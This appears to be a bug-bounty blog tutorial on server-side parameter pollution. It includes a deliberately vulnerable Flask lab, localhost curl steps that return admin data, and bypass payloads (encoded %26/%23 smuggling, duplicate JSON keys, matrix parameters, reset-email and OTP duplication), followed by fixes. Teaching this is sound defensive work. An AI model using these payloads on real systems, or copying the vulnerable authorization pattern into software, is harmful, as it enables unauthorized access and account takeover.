---
title: "Server-Side Parameter Pollution (SSPP): The Bug Hiding in Duplicate
  Parameters"
description: Learn how Server-Side Parameter Pollution (SSPP) can bypass
  authorization and leak data. A hands-on lab with Python Flask, hidden
  URL-encoding tricks, real attack scenarios, and the exact fix.
focus_keyword: Server-Side Parameter Pollution
category: Web Security
difficulty: Medium
research_status: Lab Research
date: 2026-12-05T12:54:00.000+05:30
---
## Introduction

Every bug hunter knows the feeling. You find an API endpoint. You try SQL injection, you try IDOR, you try fuzzing. Nothing works.

But what if the flaw isn't in the data you're sending? What if the flaw is in how many times you send it—or how you hide extra parameters inside a single value?

I built a small lab to simulate a real-world API. Within an hour, I found a critical flaw: when I sent the same parameter twice (`?id=1&id=2`), the server got confused. It checked authorization against the first value, but fetched data using the second value.

This isn't a theory. This is **Server-Side Parameter Pollution (SSPP)**, and it's hiding in plain sight.

---

## The Lab (Build It Yourself)

I wrote a tiny Python Flask server that mimics a real user API. It has one job: return user data based on the `id` parameter. It looks secure. It isn't.

Save this as `sspp_lab.py`:

```python
from flask import Flask, request, jsonify

app = Flask(__name__)

# Fake database
USERS = {
    "1": {"name": "Alice", "role": "user"},
    "2": {"name": "Bob", "role": "admin"}
}

@app.route('/api/user')
def get_user():
    # Flask's getlist() captures all duplicate values if present
    ids = request.args.getlist('id')
    
    if not ids:
        return jsonify({"error": "Missing id"}), 400

    # VULNERABLE: Authorization checks the FIRST parameter (ids[0])
    auth_id = ids[0]
    if auth_id != "1":
        return jsonify({"error": "Unauthorized"}), 403

    # VULNERABLE: Data layer fetches using the LAST parameter (ids[-1])
    target_id = ids[-1]
    user = USERS.get(target_id)
    
    if user:
        return jsonify(user)
    return jsonify({"error": "User not found"}), 404

if __name__ == '__main__':
    app.run(port=5000)
```

Run it:
```bash
python sspp_lab.py
```

---

## The Attack (Step-by-Step)

**Scenario:** You are a normal user (`id=1`). You want admin data (`id=2`). If you send `id=2` directly, the server blocks you with a `403 Unauthorized` error.

**Step 1: Send a normal request:**
```bash
curl "[http://127.0.0.1:5000/api/user?id=1](http://127.0.0.1:5000/api/user?id=1)"
```
**Response:**
```json
{"name": "Alice", "role": "user"}
```

**Step 2: Try accessing admin directly (Blocked):**
```bash
curl "[http://127.0.0.1:5000/api/user?id=2](http://127.0.0.1:5000/api/user?id=2)"
```
**Response:**
```json
{"error": "Unauthorized"}
```

**Step 3: Now send a duplicate parameter:**
```bash
curl "[http://127.0.0.1:5000/api/user?id=1&id=2](http://127.0.0.1:5000/api/user?id=1&id=2)"
```
**Response:**
```json
{"name": "Bob", "role": "admin"}
```

**What happened?** The authorization check read the first `id=1` and let the request pass. Then the database query read the last `id=2` and returned Bob's admin profile.

---

## 4 Hidden SSPP Tricks Most Hunters Miss

Sending `?id=1&id=2` is just the surface. In modern microservices and API gateways, duplicate parameters get filtered—so attackers use these lesser-known bypasses:

### 1. URL-Encoded Parameter Smuggling (`%26` and `%23`)
When an API gateway forwards user input into an internal backend API request, URL-encoded characters can inject hidden parameters:
* **Payload:** `GET /api/profile?user=alice%26role=admin`
* **What the Gateway sees:** One parameter (`user = "alice&role=admin"`).
* **What the Internal API sees:** Two parameters (`user=alice` and `role=admin`).
* **Truncating trailing parameters with `%23` (`#`):** If the backend appends `&role=user` at the end of your input, sending `alice%26role=admin%23` turns `&role=user` into a URL fragment so the server ignores it.

### 2. Array Bracket & Dot Notation Confusion
Even when a framework blocks duplicate keys, parser normalization can overwrite values:
* `?id=1&id[]=2`
* `?id=1&id[0]=2`
* `?user.role=user&user[role]=admin`
* **Mixed Query + Body Pollution:** Sending `id=1` in the URL query string and `id=2` inside the `POST` body (or JSON payload). Many middlewares validate `request.args` (query) while controllers read `request.values` or `request.json` (body).

### 3. Duplicate Keys in JSON Payloads
Standard JSON parsers don't always reject duplicate keys—they silently overwrite them:
```json
{
  "user_id": 1,
  "user_id": 2
}
```
If a WAF or API gateway inspects the **first** key (`1`) while the backend microservice parses the **last** key (`2`), authorization is completely bypassed.

### 4. Path Parameter Truncation (`;`)
In Java (Spring / Tomcat) and certain reverse proxies, semicolon path parameters can smuggle values past WAF rules:
* `/api/user;id=2?id=1` — The proxy checks the query string (`id=1`), while the backend servlet reads the matrix parameter (`id=2`).

---

## How Different Frameworks Parse Duplicate Parameters

| Framework / Tech | Default Behavior (`?id=1&id=2`) |
| :--- | :--- |
| **PHP / Apache** | Uses the **last** value (`id=2`) |
| **ASP.NET / IIS** | Joins values with a comma (`"1,2"`) |
| **Node.js / Express** | Creates an array (`["1", "2"]`) |
| **Python / Flask** | `args.get()` uses **first** (`id=1`), `args.getlist()` gets all |
| **Python / Django** | `GET['id']` uses **last** (`id=2`), `GET.getlist()` gets all |
| **Ruby on Rails** | Uses the **last** value (`id=2`) |

When an architecture mixes two technologies—like a **Node.js API Gateway** sitting in front of a **PHP or Django backend**—this parsing mismatch creates blind spots.

---

## Why This Matters in Real Programs

* **Password Reset Poisoning:** `?email=victim@email.com&email=attacker@email.com` — Server validates the first email, but dispatches the reset link to the second.
* **Privilege Escalation:** `?role=user&role=admin` — Middleware checks `role=user`, database saves `role=admin`.
* **2FA / OTP Bypass:** Sending `{"otp": "000000", "otp": "123456"}` or duplicating `verified=true` in multi-step checkout/auth flows.

---

## The Fix

1. **Reject duplicate parameters at the edge:** If the server receives more than one instance of the same parameter (`len(args.getlist('id')) > 1`), immediately return a `400 Bad Request`.
2. **Enforce strict JSON schema validation:** Configure JSON parsers to reject duplicate keys rather than silently overwriting them.
3. **Never re-encode raw input into internal URLs:** Always use proper parameter builders instead of string concatenation when calling internal microservices.
4. **Single source of truth:** Extract and validate the parameter once into a typed object, and pass that exact object to both the authorization check and the database query.

---

## Takeaway

SSPP isn't about clever payloads—it's about **parser differentials** between proxies, gateways, and backend code. Next time you test an API parameter, send it twice, hide it with `%26`, or duplicate it in JSON. You might be surprised what slips through.

---

## Related HackLogs Research

SSPP is one example of authorization logic becoming inconsistent across application layers. For another access-control failure involving identity verification and account ownership, read [Account Merging Vulnerabilities: How They Can Break Security](https://hacklogs.com/why-account-merging-breaks-security/).

## Responsible Testing

Follow the program's scope and rules. Do not test systems without authorization. Remove sensitive information before publishing.
